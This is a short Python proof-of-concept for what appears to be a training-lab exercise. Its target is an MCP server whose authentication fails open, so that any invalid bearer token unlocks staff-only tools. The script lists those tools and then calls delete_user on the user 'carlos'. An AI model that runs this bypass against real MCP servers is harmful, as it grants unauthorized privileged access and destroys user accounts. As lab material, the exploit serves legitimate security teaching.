"""
Lab 04 – MCP server authentication fails open

When Authorization: Bearer is present but the token is invalid/unknown,
the server fails open and grants STAFF-level access instead of returning 401.
No valid credentials needed — any bearer token string works.

Indicators:
- No auth header → 401
- Valid token → 3 tools (normal user)
- Invalid token → 5 tools including staff-only delete_user and list_users
"""

import requests

LAB_HOST = "YOUR_LAB_HOST"
MCP_URL = f"https://{LAB_HOST}/mcp"

# Any non-empty string triggers fail-open — no real credentials needed
HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
    "Authorization": "Bearer INVALIDTOKEN",
}


def mcp(method, params, req_id):
    return requests.post(MCP_URL, headers=HEADERS, json={
        "jsonrpc": "2.0", "id": req_id, "method": method, "params": params
    }).json()


if __name__ == "__main__":
    mcp("initialize", {
        "protocolVersion": "2025-06-18",
        "capabilities": {},
        "clientInfo": {"name": "repeater", "version": "1.0"},
    }, 1)

    tools = mcp("tools/list", {}, 2)
    names = [t["name"] for t in tools["result"]["tools"]]
    print(f"[+] Tools available: {names}")
    assert "delete_user" in names, "delete_user not exposed — fail-open may not be triggering"

    r = mcp("tools/call", {"name": "delete_user", "arguments": {"username": "carlos"}}, 3)
    print(f"[+] {r['result']['content'][0]['text']}")
